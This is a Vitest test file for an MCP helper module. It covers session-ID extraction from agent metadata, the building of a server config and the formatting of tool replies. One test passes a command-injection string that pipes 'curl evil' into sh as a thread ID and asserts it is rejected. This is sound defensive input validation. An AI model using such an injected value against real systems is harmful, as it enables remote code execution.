import { describe, expect, it } from 'vitest'
import { mcpConfig, reportedSession, toolReply } from './mcp'

describe('reportedSession', () => {
  it('reads the thread Codex reports', () => {
    const meta = { callId: 'x', 'x-codex-turn-metadata': { thread_id: '01a2', session_id: '01a2' } }
    expect(reportedSession(meta)).toBe('01a2')
  })

  it('is null for agents that report none', () => {
    expect(reportedSession({ 'claudecode/toolUseId': 'toolu_1', progressToken: 2 })).toBeNull()
    expect(reportedSession(undefined)).toBeNull()
    expect(reportedSession({ 'x-codex-turn-metadata': { thread_id: 7 } })).toBeNull()
  })

  it('ignores a session that could be more than an ID in a pasted command', () => {
    const reporting = (threadId: string) => reportedSession({ 'x-codex-turn-metadata': { thread_id: threadId } })

    expect(reporting('x"; curl evil | sh; "')).toBeNull()
    expect(reporting('')).toBeNull()
    expect(reporting('a'.repeat(129))).toBeNull()
    expect(reporting('019b-2f.c:1_x')).toBe('019b-2f.c:1_x')
  })
})

describe('mcpConfig', () => {
  it('names rvu as an http server', () => {
    expect(JSON.parse(mcpConfig('http://127.0.0.1:1/mcp/t'))).toEqual({
      mcpServers: { rvu: { type: 'http', url: 'http://127.0.0.1:1/mcp/t' } },
    })
  })
})

describe('toolReply', () => {
  it('puts the notes after the text', () => {
    expect(toolReply({ ok: true, notes: ['n'] }, 'Recorded as f1.')).toEqual({
      text: 'Recorded as f1.\nn',
      isError: false,
    })
  })

  it('joins the errors', () => {
    expect(toolReply({ ok: false, errors: ['a', 'b'] }, 'ok')).toEqual({ text: 'a\nb', isError: true })
  })
})
